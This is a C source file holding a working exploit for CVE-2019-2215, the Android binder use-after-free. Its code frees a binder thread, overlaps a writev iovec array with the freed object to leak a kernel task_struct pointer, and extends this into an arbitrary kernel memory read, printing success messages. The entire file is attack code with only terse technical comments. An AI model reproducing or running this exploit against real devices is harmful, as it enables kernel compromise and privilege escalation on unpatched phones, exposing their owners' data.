// Arbitrary kernel READ via CVE-2019-2215 writev UAF: iov[12] is NOT corrupted
// by the unlink, so set it directly to the target kernel address. writev uses
// unchecked copy_from_user_inatomic -> leaks kernel memory. No clobber needed.
#define _GNU_SOURCE
#include <time.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <errno.h>
#include <sched.h>
#include <signal.h>
#define BINDER_THREAD_EXIT 0x40046208ul
#define BINDER_SET_MAX_THREADS 0x40046205ul
#define BINDER_THREAD_SZ 0x134
#define WAITQUEUE_OFFSET 0x50
#define IOVEC_ARRAY_SZ (BINDER_THREAD_SZ/8)
#define PAGE 0x1000ul
static void pin_cpu(int c){unsigned long m=1UL<<c;syscall(__NR_sched_setaffinity,0,sizeof(m),&m);}
static int isKP(unsigned long p){return p>=0xc0008000ul&&p<0xf0000000ul;}
static int wait_pipe(int rfd,int exp){for(int i=0;i<10000;i++){int a=0;
    if(ioctl(rfd,FIONREAD,&a)==0&&a==exp){usleep(20000);if(ioctl(rfd,FIONREAD,&a)==0&&a==exp)return 0;}usleep(1000);}return -1;}

// leak: returns task_struct (from slab+0x130). If extra_addr!=0, also reads
// extra_len bytes from extra_addr via iov[12] into extra_out.
static int do_leak(unsigned long extra_addr, unsigned long extra_len,
                   unsigned long *task_out, unsigned char *extra_out){
    pin_cpu(0);
    int binder_fd=open("/dev/binder",O_RDONLY);if(binder_fd<0)return 0;
    int epfd=epoll_create(1000);struct epoll_event event={.events=EPOLLIN};
    int mt=2;ioctl(binder_fd,BINDER_SET_MAX_THREADS,&mt);
    epoll_ctl(epfd,EPOLL_CTL_ADD,binder_fd,&event);
    unsigned long pipeCapacity=2*PAGE,preUafBytes=1,paddingSize=pipeCapacity-preUafBytes;
    unsigned long minimumLeak=BINDER_THREAD_SZ-(WAITQUEUE_OFFSET+4);
    unsigned long leakLen=preUafBytes+minimumLeak;
    char*dummy=calloc(1,PAGE);
    struct iovec iov[IOVEC_ARRAY_SZ];memset(iov,0,sizeof(iov));
    iov[8].iov_base=dummy;iov[8].iov_len=PAGE;
    iov[9].iov_base=dummy;iov[9].iov_len=paddingSize-PAGE;
    iov[10].iov_base=NULL;iov[10].iov_len=0;
    iov[11].iov_base=dummy;iov[11].iov_len=leakLen;
    if(extra_addr){iov[12].iov_base=(void*)extra_addr;iov[12].iov_len=extra_len;}
    int pipefd[2];pipe(pipefd);fcntl(pipefd[0],F_SETPIPE_SZ,pipeCapacity);fcntl(pipefd[1],F_SETPIPE_SZ,pipeCapacity);
    int leakPipe[2];pipe(leakPipe);
    pid_t child=fork();
    if(child==0){pin_cpu(0);prctl(PR_SET_PDEATHSIG,9);close(pipefd[1]);close(leakPipe[0]);
        alarm(8);if(wait_pipe(pipefd[0],(int)pipeCapacity)!=0)_exit(2);
        epoll_ctl(epfd,EPOLL_CTL_DEL,binder_fd,&event);
        unsigned long readSz=pipeCapacity+leakLen+extra_len+16;
        unsigned char*buf=malloc(readSz);
        ssize_t got=read(pipefd[0],buf,readSz);
        fprintf(stderr,"  [child] got=%zd (want %lu)\n",got,readSz);
        unsigned long task=0;
        if(got>(ssize_t)pipeCapacity){unsigned char*k=buf+pipeCapacity;unsigned long kl=got-pipeCapacity;
            unsigned long to=(BINDER_THREAD_SZ-4)-(WAITQUEUE_OFFSET+4)-preUafBytes;
            if(kl>=to+4)memcpy(&task,k+to,4);}
        write(leakPipe[1],&task,4);
        // extra bytes come after pipeCapacity+leakLen
        if(extra_addr && got>(ssize_t)(pipeCapacity+leakLen)){
            ssize_t en=got-(pipeCapacity+leakLen); if(en>(ssize_t)extra_len)en=extra_len;
            write(leakPipe[1],buf+pipeCapacity+leakLen,en);
        }
        char d[PAGE];while(read(pipefd[0],d,PAGE)>0){}
        close(pipefd[0]);close(leakPipe[1]);free(buf);_exit(0);}
    close(pipefd[0]);close(leakPipe[1]);
    ioctl(binder_fd,BINDER_THREAD_EXIT,NULL);
    alarm(8);writev(pipefd[1],iov,IOVEC_ARRAY_SZ);alarm(0);
    close(pipefd[1]);
    unsigned long task=0;read(leakPipe[0],&task,4);
    if(extra_addr){read(leakPipe[0],extra_out,extra_len);}
    close(leakPipe[0]);int st;wait(&st);close(binder_fd);close(epfd);free(dummy);
    *task_out=task;return isKP(task);
}
int main(void){setvbuf(stderr,NULL,_IONBF,0);signal(SIGPIPE,SIG_IGN);
    unsigned long task=0;int ok=0;
    for(int i=0;i<6&&!ok;i++){ok=do_leak(0,0,&task,NULL);fprintf(stderr,"phase1 try%d task=0x%08lx %s\n",i+1,task,ok?"OK":"fail");if(!ok)sleep(1);}
    if(!ok){fprintf(stderr,"no task leak\n");return 1;}
    // read task_struct->stack (offset 4) via iov[12]
    for(int i=0;i<6;i++){
        unsigned long stack=0;unsigned long t2=0;
        int ok2=do_leak(task+4,4,&t2,(unsigned char*)&stack);
        fprintf(stderr,"read stack try%d: task=0x%08lx stack=0x%08lx %s\n",i+1,t2,stack,(ok2&&isKP(stack))?"OK":"fail");
        if(ok2&&isKP(stack)){fprintf(stderr,"SUCCESS arbitrary kernel read works! stack=0x%08lx\n",stack);break;}
        sleep(1);
    }
    return 0;}